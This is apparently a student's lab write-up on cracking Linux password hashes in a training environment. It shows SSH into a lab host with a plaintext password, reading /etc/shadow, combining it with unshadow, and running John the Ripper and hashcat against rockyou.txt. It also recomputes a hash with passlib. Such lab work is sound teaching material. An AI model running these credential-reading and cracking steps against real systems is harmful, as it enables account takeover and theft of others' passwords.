Ok, we've exhausted our password guessing tricks and now we need to see what we can do to derive passwords from hashes that we have recovered from an exploited system.  There are several tools we can use.  This lab will continue our adventures against bios.shire.local (10.0.5.21).

Figure out how to download the seclists package to kali, this may take some time.
Investigate /usr/share/seclists and spend some time exploring the Passwords/Common-Credentials sub-directory.  Trying some shorter wordlists is probably a good idea before passing in the entire rockyou.txt file to a tool.

 ```sudo apt-get install seclists ```

Investigate /usr/share/seclists and spend some time exploring the Passwords/Common-Credentials sub-directory. Trying some shorter wordlists is probably a good idea before passing in the entire rockyou.txt file to a tool.

```
cd /usr/share/seclists
ls
cd Passwords
cd Common-Credentials
ls
cd
```

ssh into one of the users:
```
ssh peregrin.took@10.0.5.21
PASSWORD=28Peregrin
sudo -i
```
# Unshadow
how to use the unshadow utility to create a file usable by John the Ripper(JtR) and then crack the unshadowed files hashes using JtR.

```
unshadow etc_passwd.txt etc_shadow.txt > unshadowed.txt
```
# cracking with john
Cracking Passwords in a Virtual Machine can be an exercise in frustration. Generally, the performance of john and hashcat are abysmal. The following [link](https://docs.google.com/document/d/17-ERdx_iSediJ5KGIssLKTu-MXLyy0Qm1xA8I12Da2Q/edit) describes how to leverage humpty.cyber.local to run your cracks on a decent physical workstation.

```
cd /usr/share/wordlists
gunzip rockyou.txt
john unshadowed.txt -wordlist:/usr/share/wordlists/rockyou.txt

```

After using JTR to cracked the passwords we can view them using the following command

`john unshadowed.txt --show`

Reverse engineer the shadow file using python.
```
ssh peregrin.took@10.0.5.21
cat /etc/shadow | grep peregrin.took
# copyed back into week6 folder under peregrin.shadow.txt 
cat peregrin.shadow.txt 
python3 -c "from passlib.hash import sha512_crypt 
print(sha512_crypt.hash('galadrielarwen111',rounds=1000,salt='qIWlkSUTixsoFc/H'))"  
```

# Hashcat
Hashcat as a tool is arguably better than JtR. The following syntax is suggested.
cracked hashes will show up in cracked.txt. the -m indicates the method or algorithm that produced the hash. Run hashcat -h, grepping for 1800 and you will see how that works. You will be using hashcat against other types of credentials in future.

```
hashcat -m 1800 -a 0 -o cracked.txt unshadowed.txt /usr/share/wordlists/rockyou.txt 
cat cracked.txt
```
# Reflection
It was an fun lab I liked it. The only thing is that it took a lot of time to go through the rockyou.txt.





